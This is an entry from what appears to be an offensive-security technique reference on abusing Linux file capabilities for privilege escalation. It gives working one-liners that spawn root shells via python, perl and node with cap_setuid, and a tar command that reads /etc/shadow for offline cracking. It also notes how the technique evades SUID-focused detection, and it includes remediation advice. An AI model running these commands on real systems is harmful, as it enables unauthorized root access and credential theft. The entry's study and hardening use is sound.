---
id: PE-LINUX-CAPABILITIES
title: "Linux Capabilities Abuse (cap_setuid)"
category: privilege-escalation
attack: ["T1548"]
platforms: ["linux", "container"]
tags: ["capabilities", "cap_setuid", "getcap", "container"]
tools: ["getcap", "gtfobins"]
risk: medium
---
# Linux Capabilities Abuse (cap_setuid)

> **ATT&CK:** T1548 · **Category:** Privilege Escalation · **Platforms:** linux, container · **OPSEC risk:** medium

## Overview

Linux capabilities split root's power into discrete privileges that can be attached to files, bypassing the all-or-nothing SUID bit. A binary carrying cap_setuid+ep can set its UID to 0; cap_dac_read_search/cap_dac_override allow reading or overwriting any file; cap_sys_ptrace enables process injection. Interpreters (python, perl, php, node) with cap_setuid are a direct root path, and capability abuse frequently evades SUID-only enumeration and is highly relevant inside containers.

## Commands

```bash
# Enumerate every file that has Linux capabilities set.
getcap -r / 2>/dev/null
# python with cap_setuid+ep sets UID 0 and spawns a shell.
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# perl with cap_setuid escalates to root.
./perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
# node with cap_setuid spawns a root shell.
./node -e 'process.setuid(0); require("child_process").spawn("/bin/sh",{stdio:[0,1,2]})'
# A binary with cap_dac_read_search reads protected files such as /etc/shadow for offline cracking.
./tar cf /tmp/sh.tar /etc/shadow; tar xf /tmp/sh.tar -O
```

## Detection & OPSEC

getcap enumeration is passive. Exploitation performs a setuid()/setgid() syscall and spawns a privileged child; auditd with setuid/execve rules and EDR can flag the UID transition, but because no SUID bit is involved, naive SUID-only hunts miss it, making this quieter than classic SUID abuse. cap_dac_read_search reads of /etc/shadow leave file-access traces only if auditd watches that path. Overall moderate noise, lower than sudo.

## Remediation

Inventory file capabilities regularly (getcap -r /) and remove any that are unnecessary (setcap -r <file>). Never grant cap_setuid/cap_setgid/cap_dac_* or cap_sys_ptrace to general-purpose interpreters. In containers, drop all capabilities by default (--cap-drop=ALL) and add back only the minimal set, run as a non-root user, and apply seccomp/AppArmor profiles. Add auditd watches on sensitive files and on setuid-family syscalls.

## References

- https://attack.mitre.org/techniques/T1548/
- https://man7.org/linux/man-pages/man7/capabilities.7.html
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation#capabilities

